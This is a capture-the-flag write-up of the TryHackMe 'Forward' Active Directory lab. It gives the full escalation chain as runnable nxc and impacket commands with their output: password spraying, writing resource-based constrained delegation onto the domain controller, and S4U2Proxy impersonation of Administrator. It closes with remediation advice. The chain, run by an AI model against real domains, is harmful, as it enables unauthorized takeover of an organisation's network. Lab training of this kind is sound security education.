# TryHackMe — Forward (Windows)

> **Platform:** TryHackMe
> **Category:** Active Directory / Assumed Breach
> **Difficulty:** Hard
> **Goal:** Escalate from a low-privileged domain user to Domain Admin

---

## [ INITIAL ACCESS GRANTED ]

```
USER > ctf.local\j.smith
PASS > JSmith@IT2024
```

> You're already in. The breach has been assumed, now it's time to move forward. Navigate through a compromised Active Directory environment, move laterally through the domain, and escalate your way to full control. The question isn't how you got in... it's how far you can go.

---

## Attack Chain Overview

```
j.smith → KeePass (Database.kdbx) → Helpdesk01! → password reuse on r.williams
→ RBCD abuse (AddAllowedToAct on DC01$) → impersonate Administrator → flag
```

---

## Enumeration

### NMAP

```bash
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-08-19 07:32:33Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: ctf.local, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 126
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: ctf.local, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49667/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49674/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49675/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49677/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49699/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
```

**Key findings:**
- Host is a **Domain Controller** — `DC01.ctf.local`
- Domain: `ctf.local`
- OS: Windows Server 2019 Build 17763
- RDP (3389) exposed with NLA disabled

---

## Foothold — j.smith via RDP

Validate the supplied credential over RDP:

```bash
nxc rdp DC01.ctf.local -u j.smith -p 'JSmith@IT2024'
```

```
RDP  10.49.161.207  3389  DC01  [*] Windows 10 or Windows Server 2016 Build 17763 (name:DC01) (domain:ctf.local) (nla:False)
RDP  10.49.161.207  3389  DC01  [+] ctf.local\j.smith:JSmith@IT2024 (Pwn3d!)
```

Connect via RDP:

```bash
xfreerdp /v:DC01.ctf.local /u:j.smith /p:'JSmith@IT2024' /cert:ignore +clipboard /dynamic-resolution
```

---

## Credential Discovery — KeePass Database

Found `Database.kdbx` in `j.smith`'s Documents folder.

> Open it directly with **KeePass 2** on the host — no cracking needed since we're already logged in as `j.smith`.

Credentials found inside:

```
# IT HELP DESK CREDENTIAL
t.jones : Helpdesk01!
```

Validate credential:

```bash
nxc rdp DC01.ctf.local -u 't.jones' -p 'Helpdesk01!'
```

---

## Lateral Movement — Password Reuse on r.williams

The `Helpdesk01!` password was shared across helpdesk accounts. Enumerate domain users then spray:

```bash
# Enumerate users
nxc smb DC01.ctf.local -u t.jones -p 'Helpdesk01!' --users
```

```
krbtgt
j.smith
t.jones
r.williams
svc.helpdesk
```

Password spray with the helpdesk password:

```bash
nxc smb DC01.ctf.local -u user.txt -p 'Helpdesk01!' --continue-on-success
```

```
SMB  10.49.161.207  445  DC01  [-] ctf.local\krbtgt:Helpdesk01! STATUS_LOGON_FAILURE
SMB  10.49.161.207  445  DC01  [-] ctf.local\j.smith:Helpdesk01! STATUS_LOGON_FAILURE
SMB  10.49.161.207  445  DC01  [+] ctf.local\t.jones:Helpdesk01!
SMB  10.49.161.207  445  DC01  [+] ctf.local\r.williams:Helpdesk01!
SMB  10.49.161.207  445  DC01  [-] ctf.local\svc.helpdesk:Helpdesk01! STATUS_LOGON_FAILURE
```

> ✅ Password reuse confirmed: `r.williams : Helpdesk01!`

---

## Privilege Escalation — RBCD Attack

### Why RBCD?

BloodHound confirms `r.williams` has **AddAllowedToAct** permission on `DC01$`. Combined with `MachineAccountQuota = 10` (authenticated users can create computer accounts), this is a textbook RBCD setup.

The attack abuses the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute — we write our controlled computer account into it, then use S4U2Proxy to impersonate Administrator.

---

### Step 1 — Create a Fake Computer Account

```bash
impacket-addcomputer 'ctf.local/r.williams:Helpdesk01!' \
  -dc-ip DC01.ctf.local \
  -computer-name 'FAKEBOX$' \
  -computer-pass 'FakePass123!'
```

---

### Step 2 — Set RBCD on DC01$

Using `r.williams`'s `AddAllowedToAct` right, write `FAKEBOX$` into the `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute of `DC01$`:

```bash
impacket-rbcd 'ctf.local/r.williams:Helpdesk01!' \
  -dc-ip DC01.ctf.local \
  -delegate-to 'DC01$' \
  -delegate-from 'FAKEBOX$' \
  -action write
```

---

### Step 3 — Request a Service Ticket as Administrator (S4U2Proxy)

```bash
impacket-getST 'ctf.local/FAKEBOX$:FakePass123!' \
  -dc-ip DC01.ctf.local \
  -spn cifs/DC01.ctf.local \
  -impersonate Administrator
```

This saves a CIFS ticket: `Administrator@cifs_DC01.ctf.local@CTF.LOCAL.ccache`

---

### Step 4 — Use the Ticket to Access the DC

```bash
export KRB5CCNAME='Administrator@cifs_DC01.ctf.local@CTF.LOCAL.ccache'

impacket-smbclient -k -no-pass \
  -dc-ip DC01.ctf.local \
  -target-ip DC01.ctf.local \
  'ctf.local/Administrator@DC01.ctf.local'
```

Inside smbclient:

```
use C$
cd Users\Administrator\Desktop
get flag.txt
```

---

## Flag

```
THM{RBCD_S4U2Pr0xy_T1ck3t_Th3ft_2_DA}
```

---

## Summary

| Step | Action | Credential |
|------|--------|------------|
| 1 | RDP as j.smith | `JSmith@IT2024` |
| 2 | Found KeePass database on host | — |
| 3 | Opened KeePass — got helpdesk cred | `Helpdesk01!` |
| 4 | Password spray → r.williams reuses same password | `Helpdesk01!` |
| 5 | Confirmed r.williams has AddAllowedToAct on DC01$ | — |
| 6 | Created fake computer account FAKEBOX$ | `FakePass123!` |
| 7 | Wrote RBCD attribute via impacket-rbcd | — |
| 8 | S4U2Proxy → impersonated Administrator | — |
| 9 | Read flag via smbclient with Kerberos ticket | — |

---

## Key Weaknesses

- **Password reuse** — `Helpdesk01!` was valid on both `t.jones` and `r.williams`. A single recovered credential unlocked a pivot to a more privileged account.
- **Excessive ACL delegation** — `r.williams` had `AddAllowedToAct` rights on the DC itself. This is effectively equivalent to Domain Admin via RBCD abuse.
- **MachineAccountQuota = 10** — any authenticated domain user could create computer accounts, enabling RBCD without needing to own an existing machine.
- **No monitoring** for `msDS-AllowedToActOnBehalfOfOtherIdentity` attribute writes or S4U2Proxy Kerberos ticket requests.

---

## Remediation

| Finding | Fix |
|---------|-----|
| Password reuse | Enforce unique passwords per account, use a PAM solution |
| AddAllowedToAct on DC | Audit and remove unnecessary delegated ACLs on high-value objects |
| MachineAccountQuota | Set to `0` unless there is a documented business need |
| No detection | Monitor for unexpected computer account creation and changes to RBCD attributes |

---

*Writeup by Setha | TryHackMe: Forward (Windows)*
